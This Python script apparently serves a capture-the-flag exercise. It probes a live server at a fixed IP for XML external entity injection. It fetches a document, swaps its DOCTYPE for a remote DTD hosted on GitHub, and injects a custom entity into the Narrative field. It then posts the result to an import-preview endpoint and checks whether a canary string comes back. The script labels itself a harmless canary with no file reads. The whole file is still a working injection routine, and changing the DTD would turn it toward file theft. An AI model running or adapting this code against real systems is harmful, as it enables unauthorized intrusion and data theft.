#!/usr/bin/env python3
"""ALT-007: one-shot harmless remote-DTD resolver canary on organizer CTF only.
One GET of public signed XML and one POST to preview. No secret file reads,
reconcile, commit, receipt or flag endpoint. Output is sanitized JSON only.
"""
import datetime as dt
import hashlib
import json
import re
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

BASE='http://89.108.127.99:8097'
CANARY='ALT07_CANARY_PUBLIC_STATIC_ONLY_20261205'
DTD_URL='https://raw.githubusercontent.com/Kuislij/CTF_BOLy/d3cc2ec9ddfb33513253b170001e3abf0b406cdb/tasks/meridian-clearing/alternate/alt07_canary.dtd'
DOC='/api/documents/CLR-2610-071.xml'
PREVIEW='/api/imports/preview'
OLD=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
NARR=b'<m:Narrative>&footer;</m:Narrative>'

def req(path,body=None):
    request=urllib.request.Request(BASE+path,method="POST" if body is not None else "GET",
       data=body,headers={'User-Agent':'Meridian-CTF-ALT07/1.0','Accept':'application/json,application/xml',
         **({'Content-Type':'application/xml'} if body is not None else {})})
    opener=urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(request,timeout=12) as res:return res.status,res.read(200001)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(200001)

def main():
    report={'experiment':'E-ALT-007','timestamp_utc':dt.datetime.now(dt.timezone.utc).isoformat(),
       'target_requests':0,'records':[],'canary_found':False,'flag_found':False}
    try:
        status,xml=req(DOC)
        report['target_requests']+=1
        report['records'].append({'path':DOC,'status':status,'size':len(xml)})
        if status!=200 or xml.count(OLD)!=1 or xml.count(NARR)!=1:raise RuntimeError('Source unavailable or unexpected XML')
        payload=xml.replace(OLD,('<\u0021DOCTYPE m:ClearingEnvelope SYSTEM "'+DTD_URL+'">').encode(),1)
        payload=payload.replace(NARR,('<m:Narrative>&alt07;</m:Narrative>').encode(),1)
        time.sleep(2.5)
        status,raw=req(PREVIEW,payload)
        report['target_requests']+=1
        try:obj=json.loads(raw)
        except ValueError:obj={}
        if not isinstance(obj,dict):obj={}
        narrative=str(obj.get('narrative',''))
        report['canary_found']=CANARY in narrative
        detail=str(obj.get('detail',''))[:180]
        detail=re.sub('CTF365\\{[^}]*\\}','[redacted]',detail)
        report['records'].append({'path':PREVIEW,'status':status,'detail':detail,
          'error':str(obj.get('error',''))[:120],
          'canary_found':CANARY in narrative,
          'narrative_length':len(narrative)})
    except Exception as exc:
        report['error_type']=type(exc).__name__
    Path('meridian_alt07_summary.json').write_text(json.dumps(report,indent=2,ensure_ascii=False)+'\n')
    print(json.dumps(report,indent=2,ensure_ascii=False))
    return 0
if __name__=="__main__":sys.exit(main())
